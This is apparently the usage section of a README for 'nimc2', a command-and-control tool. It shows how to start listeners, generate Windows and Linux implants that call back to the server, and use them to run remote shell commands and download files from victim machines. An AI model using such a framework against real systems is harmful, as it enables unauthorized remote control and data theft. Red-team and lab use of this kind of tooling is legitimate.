- The nimc2 server is based on a command line interface and it can be started using the `./server.sh` bash script in the root directory.
- You can type your commands as soon as you see the nimc2 main prompt: `(main) nimc2 >`

## Creating a listener

To create a listener use the `startlistener` command, only TCP listeners are currently supported. You can start a TCP listener using the following command: `startlistener tcp --ip:(ip) --port:(port)`. Examples:
- `startlistener tcp --ip:127.0.0.1 --port:1337`: start a TCP listener listening on `127.0.0.1:1337`
- `startlistener tcp -i:0.0.0.0 -p:1337`: start a TCP listener listening on any address, port `1337`
- `startlistener tcp -i:192.168.0.19 -p:1337`: start a TCP listener listening on `192.168.0.19:1337`

Once you created your listener, you can view it using the `listeners` command.

## Generating an implant

Generating an implant is also very easy and only takes one command: `generateimplant (listener type) (ip) (port) (platform)` or `generateimplant (listener type) (platform)`. The listener identifier is composed of 2 parts: the listener type and the listener id (e.g. tcp:0, tcp:1). Examples:
- `generateimplant -l:tcp -i:127.0.0.1 -p:1337 -P:windows`: generate an implant for windows, connecting to `127.0.0.1:1337`
- `generateimplant -l:tcp -i:127.0.0.1 -p:1337 -P:linux`: generate an implant for linux, connecting to `127.0.0.1:1337`
- `generateimplant -l:tcp:0 -P:linux`: generate an implant for linux, connecting to the `tcp:0` listener
- `generateimplant -l:tcp:0 -P:windows`: generate an implant for windows, connecting to the `tcp:0` listener

Clients will try to auto-connect to your server every 5 seconds. This is not customizable yet.

**Warning** You can't use `generateimplant (listener type) (platform)` if your listener is listening on IP `0.0.0.0`, you must specify an IP and port in that case!

## Interacting with clients

When a client connects to your server, you will get a log informing you. You can view the clients connected to your server using 2 commands:
- `clients` will show you all the clients that were and are connected currently. 
- `clientlisteners` will show you all the listeners along the clients connected to each of them. This is useful to see how your clients are connected to your server

You can begin interacting with a client using the `interact` command. Example:
- `interact 0`: start an interaction with the client with ID 0

You will notice that your prompt changed to something like this: `(username@hostname) nimc2 >`. This means you are currently interacting with a client and can send commands to it, for example:
- `shell`: enter shell mode, all commands entered afterwards (except `back` which will exit shell mode) will be sent using `shell [command]`
- `shell whoami`: run whoami on the client
- `download c:\users\andrei\desktop\flag`: download the c:\users\andrei\desktop\flag file (might not work with bigger files, be cautious!)
- `msgbox Title / Caption`: send a message box **(only windows supported!)**
- `cmd [command]`: run a command via cmd.exe **(only windows supported!)**

## Getting more help

You can use the `help` command to print all commands and `help [command name]` to get more info about a specific command